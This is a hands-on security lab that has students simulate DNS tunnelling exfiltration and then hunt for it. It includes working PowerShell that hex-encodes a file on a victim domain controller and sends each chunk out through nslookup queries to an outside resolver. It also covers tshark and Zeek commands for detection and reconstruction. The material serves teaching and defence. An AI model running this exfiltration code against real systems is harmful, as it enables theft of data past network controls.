## Lab Overview: 

In today’s lab, you will perform the following:
* Understand how DNS can be abused for data exfiltration.
* Use PowerShell to encode and exfiltrate data over DNS from a Windows system.
* Capture and analyze DNS traffic using tools like tshark, tcpdump, or Zeek.
* Decode hex-based DNS queries to reconstruct the original message.
* Identify indicators of DNS tunneling and potential detection strategies.

##  Task 1 - Simulate DNS Exfiltration from Windows

**Threat Actor System (e.g. Kali) or Threat Hunter System (e.g. Ubuntu Server)**

We will use the same traffic to play the role of the threat actor capturing the traffic and also the threat hunter using the traffic to check what is going on. So please make sure which hat you are wearing when approaching these tasks.

**Step 1:**

Run zeek capture 

![{9ECF435B-AB75-4D0B-8074-F884AF2ABF64}](https://github.com/user-attachments/assets/6d75f448-48e0-4fac-ac36-e27541fd0959)

**Step 2:**

Go to victim system (DC01) 

Let’s create a secret file to simulate classified data. This could be anything, because we are just simulating the idea: 

![{97860D27-4567-4DF6-8A83-DF999B2CB161}](https://github.com/user-attachments/assets/82907c0e-757d-45ae-964a-5062c23b7cb7)

Now, let us convert the file to hex to be sent over the network as hexadecimal numbers and not clear data.

```
Get-Content "C:\Users\Public\secret.txt" | ForEach-Object {
    [System.Text.Encoding]::UTF8.GetBytes($_) | ForEach-Object { "{0:x2}" -f $_ }
} > C:\Users\Public\secret.hex
```

**Step 3:**

In the next step, we will be using nslookup to perform DNS lookups using the data we want to exfiltrate to a remote location. 

Exfiltrate via DNS using nslookup:

```
foreach ($line in Get-Content "C:\Users\Public\secret.hex") {
    nslookup "$line.simlab.local" 192.168.56.50
}
```

## Task 2 — Detection with tshark or Zeek (Hunter Side)

**Step 1:** 

Install Tshark on ubuntu 

```Sudo apt install tshark ```


**Step 2: **


Extract DNS queries with tshark

``` tshark -r exfil.pcap -Y "dns.qry.name" -T fields -e dns.qry.name```

**Step 3:**

Reconstruct Hex file: 

```tshark -r exfil.pcap -Y "dns.qry.name contains simlab.local" -T fields -e dns.qry.name | cut -d"." -f1 | uniq > recovered.hex```

Convert hex back to original message:

```
xxd -r -p recovered.hex recovered.txt
cat recovered.txt
```

## Task #3 — Analyze with Zeek

Since Zeek generates dns.log automatically, we can check it out for the DNS activity

```cat dns.log | grep simlab.local```

Look for patterns:

* High-frequency queries
* Long subdomain labels
* Queries not matching legitimate DNS patterns

```
zeek -r exfil.pcap
cat dns.log | awk '{print $10}' | sort | uniq -c | sort -nr
```


